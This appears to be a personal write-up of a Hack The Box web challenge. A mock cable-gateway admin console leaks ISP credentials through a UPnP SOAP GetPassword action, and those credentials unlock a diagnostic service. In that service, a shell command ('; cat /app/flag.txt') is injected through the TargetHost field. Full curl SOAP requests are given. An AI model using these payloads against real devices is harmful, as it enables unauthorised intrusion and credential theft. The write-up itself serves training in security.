---
type: challenge
platform: Hack The Box
category: "web"
difficulty: "easy"
status: Documents
date_started: 2026-05-11
date_completed: 2026-05-11
tags:
  - htb
  - challenge
---

# Global Hyperlink Zone

## Overview

**Category:** web
**Difficulty:** easy
**Platform:** Hack The Box
**Date:** 2026-05-11

> [!note] Challenge Scenario
>
> > VortexLink Networking ships the GX3000 cable gateway to thousands of homes. A penetration tester has discovered that a test unit exposes an HTTP service. VortexLink insists nothing sensitive is exposed. Prove them wrong.
>
> Target is a Werkzeug/Python Flask application (Server: Werkzeug/3.1.8 Python/3.12.13) serving a cable gateway admin console. The main page shows "VortexLink GX3000 Cable Gateway — Administration Console — Firmware 4.2.1-RELEASE" with system info, WAN/LAN config, connected devices, and a UPnP/IGD Status section showing "Active" with a link to `/rootDesc.xml`.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

### UPnP Service Discovery

Fetching `/rootDesc.xml` reveals the UPnP device structure with two SOAP services under WANConnectionDevice:

1. **WANIPConnection:1** — controlURL: `/ctl/IPConn`, SCPDURL: `/WANIPCn.xml`
2. **DiagnosticService:1** — controlURL: `/ctl/Diag`, SCPDURL: `/diag.xml`

### Dangerous SOAP Actions

The SCPD file `/WANIPCn.xml` exposes actions that should never be accessible:

- `GetPassword` — returns the ISP provisioning password in plaintext
- `GetUserName` — returns the ISP admin username
- Standard actions: GetConnectionTypeInfo, GetStatusInfo, GetNATRSIPStatus, GetExternalIPAddress

The SCPD file `/diag.xml` exposes `RunNetworkTest` with parameters:

- `TargetHost` (in) — the host to test
- `TestType` (in) — ping/traceroute/dns

Critical developer comment found in `diag.xml`:

```xml
<!-- NOTE: TargetHost passed directly to shell. Sanitisation deferred to firmware 4.3.x release. -->
```

The DiagnosticService requires an `X-Diag-Key` HTTP header containing the ISP provisioning password — without it, UPnP error 606 is returned.

### Attack Chain

1. Leak credentials via WANIPConnection GetPassword/GetUserName SOAP actions
2. Use leaked password as `X-Diag-Key` to authenticate to DiagnosticService
3. Inject OS commands via unsanitized `TargetHost` parameter in RunNetworkTest

## Exploitation

### Step 1: Extract Credentials via SOAP GetPassword

```bash
curl -s -X POST http://TARGET/ctl/IPConn \
  -H 'Content-Type: text/xml; charset="utf-8"' \
  -H 'SOAPAction: "urn:schemas-upnp-org:service:WANIPConnection:1#GetPassword"' \
  -d '<?xml version="1.0" encoding="utf-8"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"
            s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
  <s:Body>
    <u:GetPassword xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:1">
    </u:GetPassword>
  </s:Body>
</s:Envelope>'
```

Response leaks credentials:

- **Username:** `vortex_isp_admin`
- **Password:** `Gx3000@ISP#2024`

### Step 2: Command Injection via RunNetworkTest

Using the leaked password as `X-Diag-Key`, inject a shell command via the `TargetHost` parameter:

```bash
curl -s -X POST http://TARGET/ctl/Diag \
  -H 'Content-Type: text/xml; charset="utf-8"' \
  -H 'SOAPAction: "urn:schemas-upnp-org:service:DiagnosticService:1#RunNetworkTest"' \
  -H 'X-Diag-Key: Gx3000@ISP#2024' \
  -d '<?xml version="1.0" encoding="utf-8"?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"
            s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
  <s:Body>
    <u:RunNetworkTest xmlns:u="urn:schemas-upnp-org:service:DiagnosticService:1">
      <TargetHost>127.0.0.1; cat /app/flag.txt</TargetHost>
      <TestType>ping</TestType>
    </u:RunNetworkTest>
  </s:Body>
</s:Envelope>'
```

The `TargetHost` value is passed directly to a shell command (e.g., `ping 127.0.0.1; cat /app/flag.txt`), achieving RCE as root. The flag is returned in the SOAP response body.

> [!info] Tools Used
>
> - `curl`

## Flag

`HTB{...}`
